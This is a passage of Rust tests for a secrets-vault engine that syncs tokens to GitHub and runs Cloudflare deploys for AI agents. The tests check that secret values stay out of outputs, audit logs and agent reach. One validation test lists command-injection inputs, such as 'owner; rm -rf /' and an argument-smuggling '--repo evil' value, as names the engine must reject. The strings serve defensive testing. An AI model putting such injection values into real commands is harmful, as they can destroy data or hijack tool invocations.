        assert!(!detail.contains(&"x".repeat(FAILURE_OUTPUT_CHARS + 1)));
        assert!(detail.len() < "stdout: ".len() + FAILURE_OUTPUT_CHARS + 16);
    }

    #[test]
    fn github_sync_rejects_malformed_names() {
        for repo in [
            "",
            "no-slash",
            "/noname",
            "owner/",
            "owner/repo/extra",
            "owner; rm -rf /",
            "owner/repo --repo evil",
            "https://github.com/owner/repo",
        ] {
            assert!(
                VaultEngine::validate_github_repo(repo).is_err(),
                "repo accepted: {repo}"
            );
        }
        for name in [
            "",
            "lowercase",
            "WITH-DASH",
            "WITH SPACE",
            "NAME;",
            "A".repeat(65).as_str(),
        ] {
            assert!(
                VaultEngine::validate_github_secret_name(name).is_err(),
                "secret accepted: {name}"
            );
        }
        assert!(VaultEngine::validate_github_repo("GATE-And-Tech/gate-2027-website").is_ok());
        assert!(VaultEngine::validate_github_secret_name("CLOUDFLARE_API_TOKEN").is_ok());
        for env in ["", "has space", "semi;colon", "a".repeat(101).as_str()] {
            assert!(
                VaultEngine::validate_github_env(env).is_err(),
                "env accepted: {env}"
            );
        }
        assert!(VaultEngine::validate_github_env("production").is_ok());
    }

    #[tokio::test]
    async fn github_sync_copies_value_without_exposing_it() {
        use std::os::unix::fs::PermissionsExt;
        let (mut engine, dir) = setup();
        grant_op(&mut engine, Operation::GithubSync);
        let fake_value = "gh-sync-fake-cloudflare-token-abcdef123456";
        engine
            .add_secret("cf-test", "CLOUDFLARE_API_TOKEN", fake_value, None)
            .unwrap();
        // Hermetic `gh`: resolves via a prepended PATH entry (original PATH
        // kept, so parallel tests spawning node/npx/sh are unaffected).
        let bindir = dir.join("bin");
        std_fs::create_dir_all(&bindir).unwrap();
        let marker = dir.join("synced-body");
        let argmarker = dir.join("synced-args");
        let argvmarker = dir.join("synced-argv");
        std_fs::write(
            bindir.join("gh"),
            format!(
                "#!/bin/sh\ncat > '{}'\nprintf '%s|%s' \"$3\" \"$5\" > '{}'\nprintf '%s' \"$*\" > '{}'\n",
                marker.display(),
                argmarker.display(),
                argvmarker.display()
            ),
        )
        .unwrap();
        std_fs::set_permissions(bindir.join("gh"), std_fs::Permissions::from_mode(0o755)).unwrap();
        let old_path = std::env::var_os("PATH").unwrap_or_default();
        let mut paths = vec![bindir.into_os_string()];
        paths.extend(std::env::split_paths(&old_path).map(|p| p.into_os_string()));
        std::env::set_var("PATH", std::env::join_paths(paths).unwrap());
        let status = engine
            .sync_github_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "owner/repo",
                "CLOUDFLARE_API_TOKEN",
                None,
                Some(&agent_ctx()),
            )
            .await;
        let status = status.unwrap();
        // Status carries names only.
        assert!(status.contains("owner/repo"));
        assert!(!status.contains(fake_value));
        // Environment-scoped sync passes --env through to gh.
        engine
            .sync_github_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "owner/repo",
                "CLOUDFLARE_API_TOKEN",
                Some("production"),
                Some(&agent_ctx()),
            )
            .await
            .unwrap();
        std::env::set_var("PATH", old_path);
        // The value reached `gh` stdin byte-for-byte and was not placed in
        // the child environment.
        assert_eq!(std_fs::read_to_string(&marker).unwrap(), fake_value);
        assert_eq!(
            std_fs::read_to_string(&argmarker).unwrap(),
            "CLOUDFLARE_API_TOKEN|owner/repo"
        );
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("GITHUB_SYNC"));
        assert!(!audit.contains(fake_value));
        let argv = std_fs::read_to_string(&argvmarker).unwrap();
        assert!(argv.contains("--env production"), "argv was: {argv}");
    }

    #[tokio::test]
    async fn sync_destination_allowlist_blocks_unlisted_repo() {
        let (mut engine, _dir) = setup();
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: crate::policy::AllowedVaults::All,
            allowed_operations: crate::policy::AllowedOperations::List(vec![Operation::GithubSync]),
            allowed_sync_keys: Some(vec!["CLOUDFLARE_API_TOKEN".into()]),
            allowed_sync_destinations: Some(vec!["owner/allowed".into()]),
            roles: Default::default(),
            vault_roles: Default::default(),
            max_ops_per_minute: 60,
            created_at: "2020-01-01T00:00:00Z".into(),
        }]);
        engine
            .add_secret("cf-test", "CLOUDFLARE_API_TOKEN", "v", None)
            .unwrap();
        let err = engine
            .sync_github_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "owner/other",
                "TOKEN",
                None,
                Some(&agent_ctx()),
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("not allowed by the agent policy"), "{err}");
    }

    #[tokio::test]
    async fn github_sync_missing_key_reports_names_only() {
        let (mut engine, _dir) = setup();
        grant_op(&mut engine, Operation::GithubSync);
        engine
            .add_secret("cf-test", "OTHER_KEY", "v", None)
            .unwrap();
        let err = engine
            .sync_github_secret(
                "cf-test",
                "NOPE",
                "owner/repo",
                "CLOUDFLARE_API_TOKEN",
                None,
                Some(&agent_ctx()),
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("NOPE"));
        assert!(err.contains("cf-test"));
    }

    #[tokio::test]
    async fn engine_meta_reports_expiry_and_timestamps() {
        let (mut engine, _dir) = setup();
        let past = "2020-01-01T00:00:00Z".to_string();
        engine
            .add_secret_with_expiry("github", "OLD", "v", Some(&past), Some(&agent_ctx()))
            .unwrap();
        engine
            .add_secret("github", "FRESH", "v", Some(&agent_ctx()))
            .unwrap();

        let meta = engine
            .secret_meta("github", "OLD", Some(&agent_ctx()))
            .unwrap();
        assert!(meta.expired, "past expiry must report expired=true");
        assert_eq!(meta.expires_at.as_deref(), Some(past.as_str()));
        assert!(!meta.unknown_timestamps);
        assert!(!meta.created_at.is_empty());

        let fresh = engine
            .secret_meta("github", "FRESH", Some(&agent_ctx()))
            .unwrap();
        assert!(!fresh.expired);
        assert!(fresh.expires_at.is_none());

        // list_keys_meta covers both, sorted by key, values never included.
        let all = engine.list_keys_meta("github", Some(&agent_ctx())).unwrap();
        let names: Vec<&str> = all.iter().map(|m| m.key.as_str()).collect();
        assert_eq!(names, vec!["FRESH", "OLD"]);
        assert!(!all[0].expired);
        assert!(all[1].expired);
    }

    #[tokio::test]
    async fn expired_keys_lists_only_expired_secrets_v2() {
        let (mut engine, _dir) = setup();
        let past = "2020-01-01T00:00:00Z".to_string();
        engine
            .add_secret_with_expiry("github", "OLD", "v", Some(&past), Some(&agent_ctx()))
            .unwrap();
        engine
            .add_secret("github", "FRESH", "v", Some(&agent_ctx()))
            .unwrap();
        engine
            .add_secret_with_expiry("github", "GONE", "v", Some(&past), Some(&agent_ctx()))
            .unwrap();

        let expired = engine.expired_keys("github", Some(&agent_ctx())).unwrap();
        assert_eq!(expired, vec!["GONE", "OLD"], "only expired keys, sorted");

        // Rotating (overwriting with a fresh, non-expiring value) clears the
        // expired state for the rotated key.
        let new_value = crate::generate::generate_secret(16, false);
        engine
            .add_secret_with_expiry("github", "OLD", &new_value, None, Some(&agent_ctx()))
            .unwrap();
        let expired = engine.expired_keys("github", Some(&agent_ctx())).unwrap();
        assert_eq!(expired, vec!["GONE"], "rotated key no longer expired");
    }

    #[tokio::test]
    async fn killswitch_blocks_ops_until_unlock() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("g", "K", "v", Some(&agent_ctx()))
            .unwrap();
        engine.kill(Some(&agent_ctx()));
        assert!(!engine.is_unlocked());

        let err = engine.list_keys("g", Some(&agent_ctx())).unwrap_err();
        let s = err.to_string();
        assert!(
            matches!(err, VaultError::Policy(_)),
            "kill must surface as a Policy error, got: {s}"
        );

        // A fresh unlock clears the marker and restores operations.
        engine.unlock(PASSWORD).unwrap();
        assert!(engine.is_unlocked());
        assert!(engine
            .list_keys("g", Some(&agent_ctx()))
            .unwrap()
            .contains(&"K".to_string()));
    }

    #[tokio::test]
    async fn idle_auto_lock_wipes_key_on_next_op() {
        let (mut engine, _dir) = setup();
        assert!(engine.is_unlocked());
        // Tiny auto-lock threshold + artificially aged last-activity.
        engine.auto_lock = Some(std::time::Duration::from_millis(1));
        engine.last_activity = std::time::Instant::now() - std::time::Duration::from_secs(5);

        // The first operation runs the central gate, which auto-locks.
        let _ = engine.list_vaults(Some(&agent_ctx()));
        assert!(!engine.is_unlocked(), "idle auto-lock must wipe the key");
    }

    #[tokio::test]
    async fn lock_requires_unlock_for_operations() {
        let (mut engine, _dir) = setup();
        engine.lock(None);
        assert!(!engine.is_unlocked());
        assert!(engine.list_keys("any", Some(&agent_ctx())).is_err());
        engine.unlock(PASSWORD).unwrap();
        assert!(engine.is_unlocked());
    }

    #[tokio::test]
    async fn validated_deploy_runner_does_not_require_generic_run_permission() {
        let (mut engine, dir) = setup();
        engine
            .add_secret(
                "cf-deploy",
                "CLOUDFLARE_API_TOKEN",
                "deployment-secret",
                Some(&agent_ctx()),
            )
            .unwrap();
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: crate::policy::AllowedVaults::List(vec!["cf-deploy".into()]),
            allowed_operations: crate::policy::AllowedOperations::List(vec![
                crate::policy::Operation::Deploy,
            ]),
            roles: Default::default(),
            vault_roles: Default::default(),
            max_ops_per_minute: 60,
            allowed_sync_keys: None,
            allowed_sync_destinations: None,
            created_at: "2020-01-01T00:00:00Z".into(),
        }]);

        let args = vec![
            "-c".to_string(),
            "printf '%s' \"$CLOUDFLARE_API_TOKEN\"".to_string(),
        ];
        let opts = RunOptions {
            cwd: Some(dir.to_str().unwrap()),
            timeout_ms: Some(30_000),
            allowed_keys: Some(&["CLOUDFLARE_API_TOKEN".to_string()]),
        };

        let generic = engine
            .run("cf-deploy", "sh", &args, &opts, Some(&agent_ctx()))
            .await
            .unwrap_err();
        assert!(generic.to_string().contains("cannot perform 'run'"));

        let deployment = engine
            .run_with_secrets(
                "cf-deploy",
                "sh",
                &args,
                &opts,
                Some(&agent_ctx()),
                "DEPLOY_RUN",
            )
            .await
            .unwrap();
        assert_eq!(deployment.code, 0);
        assert_eq!(deployment.secrets_injected, vec!["CLOUDFLARE_API_TOKEN"]);
        assert!(deployment.scrubbed);
        assert_eq!(deployment.stdout, "[REDACTED]");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn validated_deploy_spawn_handles_signals_and_descendant_pipes() {
        let mut engine = VaultEngine::with_dir(None, temp_dir());
        let signaled = engine
            .spawn(
                "sh",
                &["-c".into(), "kill -TERM $$".into()],
                &[],
                None,
                1000,
                None,
            )
            .await
            .unwrap();
        assert_ne!(signaled.code, 0);
        let started = Instant::now();
        let timed_out = engine
            .spawn(
                "sh",
                &["-c".into(), "sleep 30 & wait".into()],
                &[],
                None,
                100,
                None,
            )
            .await
            .unwrap();
        assert_eq!(timed_out.code, 124);
        assert!(started.elapsed() < Duration::from_secs(5));
        let exited = engine
            .spawn(
                "sh",
                &["-c".into(), "sleep 30 & exit 0".into()],
                &[],
                None,
                1000,
                None,
            )
            .await
            .unwrap();
        assert_eq!(exited.code, 0);
        assert!(started.elapsed() < Duration::from_secs(5));
    }

    #[tokio::test]
    async fn validated_deploy_target_enforces_boundary_end_to_end() {
        let (mut engine, _vault_dir) = setup();
        let dir = std::env::current_dir()
            .unwrap()
            .join("target")
            .join(format!(
                "deploy-fixture-{}-{}",
                std::process::id(),
                TEST_COUNTER.fetch_add(1, Ordering::SeqCst)
            ));
        std_fs::create_dir_all(&dir).unwrap();
        let dir = std_fs::canonicalize(dir).unwrap();
        let config = r#"{"name":"test-worker","main":"index.js"}"#;
        std_fs::write(dir.join("wrangler.jsonc"), config).unwrap();
        std_fs::write(dir.join("package.json"), r#"{"scripts":{"build":"node build.cjs","predeploy":"node guard.cjs","deploy":"node deploy.cjs"}}"#).unwrap();
        std_fs::write(dir.join("build.cjs"), r#"
            const fs = require('fs');
            if (process.env.CLOUDFLARE_API_TOKEN || process.env.PRIVATE_KEY || process.env.VAULTLY_MASTER_PASSWORD) process.exit(19);
            fs.writeFileSync('built', 'ok');
            if (fs.existsSync('tamper')) fs.writeFileSync('wrangler.jsonc', '{"name":"wrong-worker","main":"index.js"}');
        "#).unwrap();
        std_fs::write(
            dir.join("guard.cjs"),
            r#"
            const fs = require('fs');
            if (fs.existsSync('refuse')) { console.log('guard-refused-because-refuse-file-present'); process.exit(23); }
            fs.writeFileSync('guarded', 'ok');
        "#,
        )
        .unwrap();
        std_fs::write(dir.join("deploy.cjs"), r#"
            const fs = require('fs');
            if (!fs.existsSync('built') || !fs.existsSync('guarded')) process.exit(25);
            if (process.env.CLOUDFLARE_API_TOKEN !== 'fake-deploy-credential' || process.env.PRIVATE_KEY || process.env.VAULTLY_MASTER_PASSWORD) process.exit(26);
            console.log(process.env.CLOUDFLARE_API_TOKEN);
            console.error(process.env.CLOUDFLARE_API_TOKEN);
            fs.writeFileSync('published', 'ok');
        "#).unwrap();
        for (name, value) in [
            ("CLOUDFLARE_API_TOKEN", "fake-deploy-credential"),
            ("CLOUDFLARE_ACCOUNT_ID", "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),
            ("PRIVATE_KEY", "fake-unrelated-credential"),
        ] {
            engine.add_secret("cf-test", name, value, None).unwrap();
        }
        let target = DeploymentTarget {
            id: "fixture-worker".into(),
            provider: DeploymentProvider::Worker,
            vault: "cf-test".into(),
            account_id: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa".into(),
            project: "test-worker".into(),
            project_dir: dir.to_string_lossy().into(),
            build_command: "npm run build".into(),
            output_dir: ".".into(),
            branch: None,
            worker_package_deploy: true,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: None,
            config_digest: None,
            created_at: "2026-01-01T00:00:00Z".into(),
        };
        engine
            .store
            .save_deployment_targets(std::slice::from_ref(&target))
            .unwrap();
        let ctx = agent_ctx();
        let result = engine.deploy_target(&target, Some(&ctx)).await.unwrap();
        assert_eq!(result.status, "success");
        assert!(dir.join("published").exists());
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("DEPLOY_RUN"));
        assert!(!audit.contains("fake-deploy-credential"));
        assert!(!audit.contains("fake-unrelated-credential"));
        assert!(engine
            .run("cf-test", "node", &[], &RunOptions::default(), Some(&ctx))
            .await
            .is_err());

        std_fs::remove_file(dir.join("published")).unwrap();
        std_fs::write(dir.join("refuse"), "1").unwrap();
        let refusal = engine
            .deploy_target(&target, Some(&ctx))
            .await
            .unwrap_err()
            .to_string();
        assert!(refusal.contains("Worker deployment for target"));
        // The guard's stdout refusal reason must reach the agent (no human
        // re-run needed), while injected credential values must never leak.
        assert!(refusal.contains("guard-refused-because-refuse-file-present"));
        assert!(!refusal.contains("fake-deploy-credential"));
        assert!(!refusal.contains("fake-unrelated-credential"));
        assert!(!dir.join("published").exists());
        std_fs::remove_file(dir.join("refuse")).unwrap();

        std_fs::write(dir.join("tamper"), "1").unwrap();
        assert!(engine
            .deploy_target(&target, Some(&ctx))
            .await
            .unwrap_err()
            .to_string()
            .contains("no longer matches"));
        assert!(!dir.join("published").exists());
        std_fs::remove_file(dir.join("tamper")).unwrap();
        std_fs::write(dir.join("wrangler.jsonc"), config).unwrap();

        let mut changed = target.clone();
        changed.project = "wrong-worker".into();
        assert!(engine
            .deploy_target(&changed, Some(&ctx))
            .await
            .unwrap_err()
            .to_string()
            .contains("not registered"));
        engine
            .add_secret(
                "cf-test",
                "CLOUDFLARE_ACCOUNT_ID",
                "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb",
                None,
            )
            .unwrap();
        assert!(engine
            .deploy_target(&target, Some(&ctx))
            .await
            .unwrap_err()
            .to_string()
            .contains("different Cloudflare account"));
        engine
            .add_secret("cf-test", "CLOUDFLARE_ACCOUNT_ID", &target.account_id, None)
            .unwrap();
        engine
            .add_secret_with_expiry(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "fake-deploy-credential",
                Some("2020-01-01T00:00:00Z"),
                None,
            )
            .unwrap();
        assert!(engine
            .deploy_target(&target, Some(&ctx))
            .await
            .unwrap_err()
            .to_string()
            .contains("expired"));
        assert!(!dir.join("published").exists());

        engine.kill(Some(&ctx));
        assert!(engine
            .deploy_target(&target, Some(&ctx))
            .await
            .unwrap_err()
            .to_string()
            .contains("Killswitch"));
        std_fs::remove_dir_all(&dir).unwrap();
    }

    #[tokio::test]
    async fn add_lists_and_deletes_secrets() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("github", "GITHUB_TOKEN", "ghp_456", Some(&agent_ctx()))
            .unwrap();
        assert_eq!(
            engine.list_vaults(Some(&agent_ctx())).unwrap(),
            vec!["github"]
        );
        assert_eq!(
            engine.list_keys("github", Some(&agent_ctx())).unwrap(),
            vec!["GITHUB_TOKEN"]
        );
        assert!(engine
            .delete_secret("github", "GITHUB_TOKEN", Some(&agent_ctx()))
            .unwrap());
        assert_eq!(
            engine.list_keys("github", Some(&agent_ctx())).unwrap(),
            Vec::<String>::new()
        );
    }

    #[tokio::test]
    async fn agents_cannot_delete_vaults() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("github", "K", "v", Some(&agent_ctx()))
            .unwrap();
        let err = engine
            .delete_vault("github", Some(&agent_ctx()))
            .unwrap_err();
        assert!(err.to_string().contains("Permission denied"));
    }

    #[tokio::test]
    async fn wrong_password_keeps_engine_locked() {
        let dir = temp_dir();
        let mut engine = VaultEngine::with_dir(None, dir);
        engine.store.init_vault(PASSWORD).unwrap();
        let err = engine.unlock("wrong-password").unwrap_err();
        assert!(matches!(err, VaultError::WrongPassword), "got {err}");
        assert!(!engine.is_unlocked());
    }

    #[tokio::test]
    async fn agents_cannot_read_values() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("github", "K", "v", Some(&agent_ctx()))
            .unwrap();
        let err = engine
            .get_secret_value("github", "K", Some(&agent_ctx()))
            .unwrap_err();
        assert!(err.to_string().contains("Permission denied"));
        // Human can
        assert_eq!(engine.get_secret_value("github", "K", None).unwrap(), "v");
    }

    #[tokio::test]
    async fn audit_logs_structured_entries() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("github", "K", "SECRET-VALUE-9", Some(&agent_ctx()))
            .unwrap();
        let log = engine.get_audit_log(50);
        let joined = log.join("\n");
        assert!(joined.contains("\"action\":\"ADD\""));
        assert!(joined.contains("\"action\":\"UNLOCK\""));
        assert!(!joined.contains("SECRET-VALUE-9"));
        assert!(joined.contains("\"agent\":\"test-agent\""));
    }

    #[tokio::test]
    async fn kill_locks_and_audits() {
        let (mut engine, _dir) = setup();
        engine.kill(None);
        assert!(!engine.is_unlocked());
        let joined = engine.get_audit_log(50).join("\n");
        assert!(joined.contains("\"action\":\"KILL\""));
    }

    #[tokio::test]
    async fn concurrent_writes_are_serialized_without_loss() {
        let dir = temp_dir();
        {
            let engine = VaultEngine::with_dir(None, dir.clone());
            engine.store.init_vault(PASSWORD).unwrap();
        }
        let mut handles = Vec::new();
        for i in 0..8 {
            let dir = dir.clone();
            handles.push(tokio::spawn(async move {
                let mut engine = VaultEngine::with_dir(None, dir);
                engine.unlock(PASSWORD).unwrap();
                engine
                    .add_secret("cv", &format!("K{i}"), &format!("v{i}"), Some(&agent_ctx()))
                    .unwrap();
            }));
        }
        for h in handles {
            h.await.unwrap();
        }
        let mut engine = VaultEngine::with_dir(None, dir.clone());
        engine.unlock(PASSWORD).unwrap();
        let keys = engine.list_keys("cv", Some(&agent_ctx())).unwrap();
        for i in 0..8 {
            assert!(
                keys.contains(&format!("K{i}")),
                "missing K{i} — write lost under concurrency; keys={keys:?}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn engine_audit_lines_are_chained_and_verifiable() {
        let (mut engine, dir) = setup();
        engine
            .add_secret("g", "K", "v", Some(&agent_ctx()))
            .unwrap();
        engine.list_keys("g", Some(&agent_ctx())).unwrap();
        let all = engine.get_audit_log(100);
        assert!(
            all.len() >= 3,
            "expected several audit entries, got {}",
            all.len()
        );
        for line in &all {
            let v: serde_json::Value = serde_json::from_str(line).unwrap();
            assert!(
                v.get("prevHash").and_then(|s| s.as_str()).is_some(),
                "engine audit entry missing prevHash: {line}"
            );
        }
        assert!(
            engine.store().verify_audit_chain().unwrap().is_empty(),
            "engine-written audit chain must verify clean"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn lock_blocks_operations_until_unlock() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("g", "K", "v", Some(&agent_ctx()))
            .unwrap();
        engine.lock(None);
        assert!(!engine.is_unlocked());
        let err = engine.list_keys("g", Some(&agent_ctx())).unwrap_err();
        assert!(
            err.to_string().contains("lock"),
            "expected locked error, got: {err}"
        );
        // Re-unlocking restores access.
        engine.unlock(PASSWORD).unwrap();
        assert!(engine.is_unlocked());
        let keys = engine.list_keys("g", Some(&agent_ctx())).unwrap();
        assert!(keys.contains(&"K".to_string()));
    }

    #[tokio::test]
    async fn ttl_expiry_wipes_key_from_memory() {
        let (mut engine, _dir) = setup();
        engine.session_ttl = Duration::from_millis(50);
        engine
            .add_secret("g", "K", "v", Some(&agent_ctx()))
            .unwrap();
        tokio::time::sleep(Duration::from_millis(80)).await;
        let err = engine.list_keys("g", Some(&agent_ctx())).unwrap_err();
        assert!(err.to_string().contains("expired"), "{}", err);
        assert!(engine.key.is_none(), "key must be zeroed on TTL expiry");
    }

    // ─── Cloudflare auth modes (ported from test/cf.test.ts) ──

    #[derive(Debug)]
    struct CapturedRequest {
        method: String,
        path: String,
        headers: Vec<(String, String)>,
        body: String,
    }

    impl CapturedRequest {
        fn header(&self, name: &str) -> Option<&str> {
            self.headers
                .iter()
                .find(|(k, _)| k.eq_ignore_ascii_case(name))
                .map(|(_, v)| v.as_str())
        }
    }

    /// Local HTTP server that captures one request and answers with canned JSON.
    async fn spawn_cf_server(
        resp_json: &str,
    ) -> (
        String,
        std::sync::Arc<std::sync::Mutex<Vec<CapturedRequest>>>,
    ) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let requests: std::sync::Arc<std::sync::Mutex<Vec<CapturedRequest>>> =
            std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let resp_body = resp_json.to_string();
        let reqs = requests.clone();
        tokio::spawn(async move {
            loop {
                let (mut sock, _) = match listener.accept().await {
                    Ok(s) => s,
                    Err(_) => break,
                };
                let reqs = reqs.clone();
                let resp_body = resp_body.clone();
                tokio::spawn(async move {
                    let mut buf = Vec::new();
                    let mut tmp = [0u8; 2048];
                    let header_end = loop {
                        match sock.read(&mut tmp).await {
                            Ok(0) | Err(_) => break None,
                            Ok(n) => {
                                buf.extend_from_slice(&tmp[..n]);
                                if let Some(i) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                                    break Some(i);
                                }
                            }
                        }
                    };
                    let Some(end) = header_end else { return };
                    let head = String::from_utf8_lossy(&buf[..end]).to_string();
                    let mut lines = head.lines();
                    let req_line = lines.next().unwrap_or("").to_string();
                    let mut headers = Vec::new();
                    let mut content_length = 0usize;
                    for l in lines {
                        if let Some((k, v)) = l.split_once(':') {
                            let k = k.trim().to_string();
                            let v = v.trim().to_string();
                            if k.eq_ignore_ascii_case("content-length") {
                                content_length = v.parse().unwrap_or(0);
                            }
                            headers.push((k, v));
                        }
                    }
                    while buf.len() < end + 4 + content_length {
                        match sock.read(&mut tmp).await {
                            Ok(0) | Err(_) => break,
                            Ok(n) => buf.extend_from_slice(&tmp[..n]),
                        }
                    }
                    let body = String::from_utf8_lossy(&buf[end + 4..end + 4 + content_length])
                        .to_string();
                    let parts: Vec<&str> = req_line.split_whitespace().collect();
                    reqs.lock().unwrap().push(CapturedRequest {
                        method: parts.first().unwrap_or(&"").to_string(),
                        path: parts.get(1).unwrap_or(&"").to_string(),
                        headers,
                        body,
                    });
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        resp_body.len(),
                        resp_body
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                });
            }
        });
        (format!("http://{}", addr), requests)
    }

    #[derive(Clone, Copy)]
    struct MockRoute {
        method: &'static str,
        path_prefix: &'static str,
        status: u16,
        body: &'static str,
    }

    /// Route-aware variant of the canned server: matches (method, path
    /// prefix) in order, answering 404 JSON when nothing matches.
    async fn spawn_cf_router(
        routes: Vec<MockRoute>,
    ) -> (
        String,
        std::sync::Arc<std::sync::Mutex<Vec<CapturedRequest>>>,
    ) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let requests: std::sync::Arc<std::sync::Mutex<Vec<CapturedRequest>>> =
            std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let reqs = requests.clone();
        tokio::spawn(async move {
            loop {
                let (mut sock, _) = match listener.accept().await {
                    Ok(s) => s,
                    Err(_) => break,
                };
                let reqs = reqs.clone();
                let routes = routes.clone();
                tokio::spawn(async move {
                    let mut buf = Vec::new();
                    let mut tmp = [0u8; 2048];
                    let header_end = loop {
                        match sock.read(&mut tmp).await {
                            Ok(0) | Err(_) => break None,
                            Ok(n) => {
                                buf.extend_from_slice(&tmp[..n]);
                                if let Some(i) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                                    break Some(i);
                                }
                            }
                        }
                    };
                    let Some(end) = header_end else { return };
                    let head = String::from_utf8_lossy(&buf[..end]).to_string();
                    let mut lines = head.lines();
                    let req_line = lines.next().unwrap_or("").to_string();
                    let mut headers = Vec::new();
                    let mut content_length = 0usize;
                    for l in lines {
                        if let Some((k, v)) = l.split_once(':') {
                            let k = k.trim().to_string();
                            let v = v.trim().to_string();
                            if k.eq_ignore_ascii_case("content-length") {
                                content_length = v.parse().unwrap_or(0);
                            }
                            headers.push((k, v));
                        }
                    }
                    while buf.len() < end + 4 + content_length {
                        match sock.read(&mut tmp).await {
                            Ok(0) | Err(_) => break,
                            Ok(n) => buf.extend_from_slice(&tmp[..n]),
                        }
                    }
                    let body = String::from_utf8_lossy(&buf[end + 4..end + 4 + content_length])
                        .to_string();
                    let parts: Vec<&str> = req_line.split_whitespace().collect();
                    let method = parts.first().unwrap_or(&"").to_string();
                    let path = parts.get(1).unwrap_or(&"").to_string();
                    let (status, resp_body) = routes
                        .iter()
                        .find(|r| method == r.method && path.starts_with(r.path_prefix))
                        .map(|r| (r.status, r.body))
                        .unwrap_or((
                            404,
                            r#"{"success":false,"errors":[{"code":7003,"message":"not found"}]}"#,
                        ));
                    reqs.lock().unwrap().push(CapturedRequest {
                        method,
                        path,
                        headers,
                        body,
                    });
                    let reason = match status {
                        200 => "OK",
                        201 => "Created",
                        400 => "Bad Request",
                        404 => "Not Found",
                        _ => "OK",
                    };
                    let resp = format!(
                        "HTTP/1.1 {status} {reason}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        resp_body.len(),
                        resp_body
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                });
            }
        });
        (format!("http://{}", addr), requests)
    }

    fn cf_setup() -> (VaultEngine, PathBuf) {
        let (mut engine, dir) = setup();
        engine
            .add_secret("cf", "CLOUDFLARE_ACCOUNT_ID", "acc-123", Some(&agent_ctx()))
            .unwrap();
        (engine, dir)
    }
    #[tokio::test]
    async fn engine_cf_accounts_detects_auth_methods_without_values() {
        let (mut engine, _dir) = setup();
        // token-based account
        engine
            .add_secret(
                "cf-personal",
                "CLOUDFLARE_API_TOKEN",
                "tok-secret-1",
                Some(&agent_ctx()),
            )
            .unwrap();
        engine
            .add_secret(
                "cf-personal",
                "CLOUDFLARE_ACCOUNT_ID",
                "acc-1",
                Some(&agent_ctx()),
            )
            .unwrap();
        // email+key based account, no account id
        engine
            .add_secret(
                "cf-work",
                "CLOUDFLARE_EMAIL",
                "admin@example.com",
                Some(&agent_ctx()),
            )
            .unwrap();
        engine
            .add_secret(
                "cf-work",
                "CLOUDFLARE_API_KEY",
                "key-secret-2",
                Some(&agent_ctx()),
            )
            .unwrap();
        // non-CF vault must be excluded
        engine
            .add_secret("github", "GITHUB_TOKEN", "ghp-3", Some(&agent_ctx()))
            .unwrap();

        let accounts = engine.list_cf_accounts(Some(&agent_ctx())).unwrap();
        assert_eq!(accounts.len(), 2);
        let personal = accounts.iter().find(|a| a.vault == "cf-personal").unwrap();
        assert_eq!(personal.auth, "token");
        assert!(personal.has_account_id);
        let work = accounts.iter().find(|a| a.vault == "cf-work").unwrap();
        assert_eq!(work.auth, "email+key");
        assert!(!work.has_account_id);
        // serialized output must never contain a secret value
        let ser = serde_json::to_string(&accounts).unwrap();
        assert!(!ser.contains("tok-secret-1"));
        assert!(!ser.contains("key-secret-2"));
        assert!(!ser.contains("ghp-3"));

        // Default agent policy permits cf-api + deploy on every account.
        assert!(personal.cf_api && personal.deploy);
        assert!(work.cf_api && work.deploy);

        // Set a label; it must surface and survive a subsequent write.
        engine
            .set_account_label("cf-personal", Some("Personal"), Some(&agent_ctx()))
            .unwrap();
        engine
            .add_secret("cf-personal", "EXTRA", "v", Some(&agent_ctx()))
            .unwrap();
        let accounts = engine.list_cf_accounts(Some(&agent_ctx())).unwrap();
        let personal = accounts.iter().find(|a| a.vault == "cf-personal").unwrap();
        assert_eq!(personal.label.as_deref(), Some("Personal"));

        // Clearing the label removes it.
        engine
            .set_account_label("cf-personal", None, Some(&agent_ctx()))
            .unwrap();
        let accounts = engine.list_cf_accounts(Some(&agent_ctx())).unwrap();
        let personal = accounts.iter().find(|a| a.vault == "cf-personal").unwrap();
        assert_eq!(personal.label, None);
    }

    #[tokio::test]
